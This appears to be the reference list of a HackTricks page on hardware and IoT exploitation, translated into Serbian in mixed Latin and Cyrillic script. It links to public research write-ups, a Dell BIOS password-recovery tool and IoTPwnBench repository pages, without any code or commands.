- [4] [Iskorišćavanje zero-day ranjivosti u napuštenom hardveru – blog Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [Kako mi je pametni uređaj od 20 dolara omogućio pristup vašem domu](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Sada me vidiš: sada si hakovan](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv – Iskorišćavanje Tesla Wall Connector-a preko priključka za punjenje – 2. deo: zaobilaženje zaštite od vraćanja na stariju verziju](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Neka zatreperi: iskorišćavanje Philips Hue Bridge-a putem bežičnog ažuriranja](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [ROOT Tesla OS на QEMU-у, 1. део: распакивање](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Документација Linux кернела — dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [ROOT Tesla OS на QEMU-у, 2. део: отклањање грешака и поправке](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [BIOS лозинке компаније Dell: слаба XOR енкрипција омогућава опоравак из SPI флеша (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn — алат за опоравак BIOS лозинке компаније Dell](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — Обнављање знања о хардверском хаковању, 2. део](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Како и зашто смо хаковали хардверски новчаник Cypherock: цела прича](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [Прочитај ме за IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [IoTPwnBench сценарији и корисни подаци за изворне уређаје](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [IoTPwnBench исправљени близанци и водич за израду фирмвера](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [IoTPwnBench скрипта за избор израде](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Hakovanje My Arcade Contra Pocket Player uređaja – II deo](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
